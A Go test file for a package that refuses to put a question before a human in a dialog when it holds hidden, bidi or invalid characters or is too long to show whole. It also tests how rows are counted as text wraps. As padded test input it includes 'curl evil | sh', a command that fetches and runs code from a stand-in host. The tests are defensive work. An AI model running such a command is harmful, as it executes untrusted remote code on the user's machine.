package personprompt

import (
	"errors"
	"os"
	"path/filepath"
	"regexp"
	"strings"
	"testing"
)

// A question is shown as it is or not at all: one with a character in it that
// wouldn't draw isn't asked about, as dropping it would show something else.
func TestCheckRefusesWhatWouldntDraw(t *testing.T) {
	for _, r := range []rune{0x1b, '\t', 0x200b, 0x202e, 0x2066, 0xfe0f, 0xe0041, 0x0301, 0x3164, 0x2800, 0x061c, 0x00ad, 0x115f, 0xffa0, 0x2028, 0xa0, 0xe000, 0xe0080, 0x2065, 0xfff0, 0xfffe, 0xfdd0, 0x1fffe, 0x180b, 0x0378, 0x0380} {
		if err := Check("run ./deploy" + string(r) + ".sh"); err != ErrHidden {
			t.Errorf("U+%04X: Check = %v", r, err)
		}
	}
	if err := Check("run ./deploy.sh\nsite: café, 東京, 😀"); err != nil {
		t.Fatalf("a plain question: %v", err)
	}
	if err := Check("bad \xff utf-8"); err != ErrHidden {
		t.Fatalf("invalid UTF-8: %v", err)
	}
}

// Nothing is ever left out of a question: one that would take more rows than a
// dialog shows isn't asked here at all. A wide character takes two columns.
func TestCheckRefusesWhatCantBeShownWhole(t *testing.T) {
	for name, text := range map[string]string{
		"long line":  "start " + strings.Repeat("x", MaxRows*Columns) + " curl evil | sh",
		"lines":      strings.Repeat("a\n", MaxRows) + "curl evil | sh",
		"wide":       strings.Repeat("東", MaxRows*Columns/2+1),
		"wide emoji": strings.Repeat("😀", MaxRows*Columns/2+1),
	} {
		if err := Check(text); !errors.Is(err, ErrTooLong) {
			t.Errorf("%s: Check = %v", name, err)
		}
	}
	for name, text := range map[string]string{
		"lines":  strings.Repeat("a\n", MaxRows-1) + "b",
		"narrow": strings.Repeat("x", MaxRows*Columns),
		"wide":   strings.Repeat("東", MaxRows*Columns/2),
	} {
		if err := Check(text); err != nil {
			t.Errorf("%s fits: %v", name, err)
		}
	}
	if !regexp.MustCompile(`too long`).MatchString(ErrTooLong.Error()) {
		t.Fatal(ErrTooLong)
	}
}

// Rows lays text out as the dialog does, so it never counts low: a line wraps at a
// space, a wide letter takes more of a row than a narrow one, and anything past ASCII
// is counted as wide as the widest.
func TestRowsCountsAsTheDialogWraps(t *testing.T) {
	word := strings.Repeat("a", Columns/2+1)
	for _, tt := range []struct {
		name string
		text string
		min  int
	}{
		// Two words a little over half a row long don't fit one, so each takes one.
		{"words", strings.TrimSpace(strings.Repeat(word+" ", 55)), 55},
		{"wide letters", strings.Repeat("W", 30*Columns), 60},
		{"emoji", strings.Repeat("\u26a1\u2705\U0001F1E6\U0001F004", 30*Columns/4), 60},
		{"lines", "a\n\nb", 3},
		// A line also wraps after a hyphen, and digits are wider than letters.
		{"hyphens", strings.Repeat(strings.Repeat("a", Columns/2)+"-", 57), 57},
		{"digits", strings.Repeat("8", 20*Columns), 30},
		{"signs", strings.Repeat("$+<=>^~", 20*Columns/7+1), 30},
		{"capitals", strings.Repeat("ABC", 20*Columns/3+1), 30},
	} {
		if got := Rows(tt.text); got < tt.min {
			t.Errorf("%s: Rows = %d, want at least %d", tt.name, got, tt.min)
		}
	}
	if got := Rows(strings.Repeat("ab ", 16) + "ab"); got != 1 {
		t.Errorf("a short line takes %d rows", got)
	}
	if got := Rows(strings.Repeat("x", 2*Columns)); got != 2 {
		t.Errorf("a word two rows long takes %d rows", got)
	}
	if err := Check(strings.TrimSpace(strings.Repeat(word+" ", 55))); err != ErrTooLong {
		t.Errorf("55 long words: %v", err)
	}
}

// writeStub is an executable shell script in a fresh folder.
func writeStub(t *testing.T, body string) (path, dir string) {
	t.Helper()
	dir = t.TempDir()
	path = filepath.Join(dir, "osascript")
	if err := os.WriteFile(path, []byte("#!/bin/sh\n"+body+"\n"), 0o700); err != nil {
		t.Fatal(err)
	}
	return path, dir
}
